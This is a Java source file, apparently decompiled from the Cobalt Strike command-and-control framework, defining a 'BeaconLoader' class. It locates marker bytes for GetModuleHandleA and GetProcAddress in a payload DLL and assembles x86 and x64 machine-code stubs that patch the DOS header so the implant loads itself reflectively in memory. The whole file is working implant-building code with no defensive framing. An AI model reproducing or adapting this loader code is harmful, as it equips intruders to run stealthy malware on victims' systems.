package pe;

import aggressor.AggressorClient;
import aggressor.DataUtils;
import common.AssertUtils;
import common.CommonUtils;
import common.Packer;

public class BeaconLoader {
    public static boolean hasLoaderHint(AggressorClient aggressorClient, byte[] var1, String var2) {
        return DataUtils.getProfile(aggressorClient.getData()).option(".stage.smartinject") && hasLoaderHintX(var1, var2);
    }

    public static boolean hasLoaderHintX(byte[] var0, String var1) {
        return var0.length > 4096 && getLoaderHint(var0, var1, "GetModuleHandleA") >= 0 && getLoaderHint(var0, var1, "GetProcAddress") >= 0;
    }

    public static int getLoaderHint(byte[] var0, String arch, String var2) {
        AssertUtils.TestSetValue(arch, "x86, x64");
        AssertUtils.TestSetValue(var2, "GetProcAddress, GetModuleHandleA");
        int var3 = -1;
        if ("x86".equals(arch)) {
            if ("GetModuleHandleA".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("ÔAAAA"), 1024, var0.length) + 1;
                if (var3 == 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("qWvK"), 1024, var0.length);
                }
            } else if ("GetProcAddress".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("ØBBBB"), 1024, var0.length) + 1;
                if (var3 == 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("KvWq"), 1024, var0.length);
                }
            }
        } else if ("x64".equals(arch)) {
            if ("GetModuleHandleA".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("AAAAAAAA"), 1024, var0.length);
                if (var3 < 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("QWVKQWVK"), 1024, var0.length);
                }
            } else if ("GetProcAddress".equals(var2)) {
                var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("BBBBBBBB"), 1024, var0.length);
                if (var3 < 0) {
                    var3 = CommonUtils.indexOf(var0, CommonUtils.toBytes("KVWQKVWQ"), 1024, var0.length);
                }
            }
        }

        return var3;
    }

    public static byte[] getDOSHeaderPatchX86(byte[] var0, int var1) {
        return getDOSHeaderPatchX86(var0, var1, 1453503984);
    }

    public static byte[] getDOSHeaderPatchX86(byte[] var0, int var1, int var2) {
        Packer packer = new Packer();
        packer.little();
        packer.append(var0);
        packer.addByte(232);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(91);
        packer.addByte(137);
        packer.addByte(223);
        packer.addByte(85);
        packer.addByte(137);
        packer.addByte(229);
        packer.addByte(129);
        packer.addByte(195);
        packer.addInt(var1 - (5 + var0.length));
        packer.addByte(255);
        packer.addByte(211);
        packer.addByte(104);
        packer.addInt(var2);
        packer.addByte(104);
        packer.addByte(4);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(87);
        packer.addByte(255);
        packer.addByte(208);
        return packer.getBytes();
    }

    public static byte[] getDOSHeaderPatchX64(byte[] var0, int var1) {
        return getDOSHeaderPatchX64(var0, var1, 1453503984);
    }

    public static byte[] getDOSHeaderPatchX64(byte[] var0, int var1, int var2) {
        Packer packer = new Packer();
        packer.little();
        packer.append(var0);
        packer.addByte(85);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(229);
        packer.addByte(72);
        packer.addByte(129);
        packer.addByte(236);
        packer.addByte(32);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(72);
        packer.addByte(141);
        packer.addByte(29);
        packer.addInt(-18 - var0.length);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(223);
        packer.addByte(72);
        packer.addByte(129);
        packer.addByte(195);
        packer.addInt(var1);
        packer.addByte(255);
        packer.addByte(211);
        packer.addByte(65);
        packer.addByte(184);
        packer.addInt(var2);
        packer.addByte(104);
        packer.addByte(4);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(0);
        packer.addByte(90);
        packer.addByte(72);
        packer.addByte(137);
        packer.addByte(249);
        packer.addByte(255);
        packer.addByte(208);
        return packer.getBytes();
    }
}
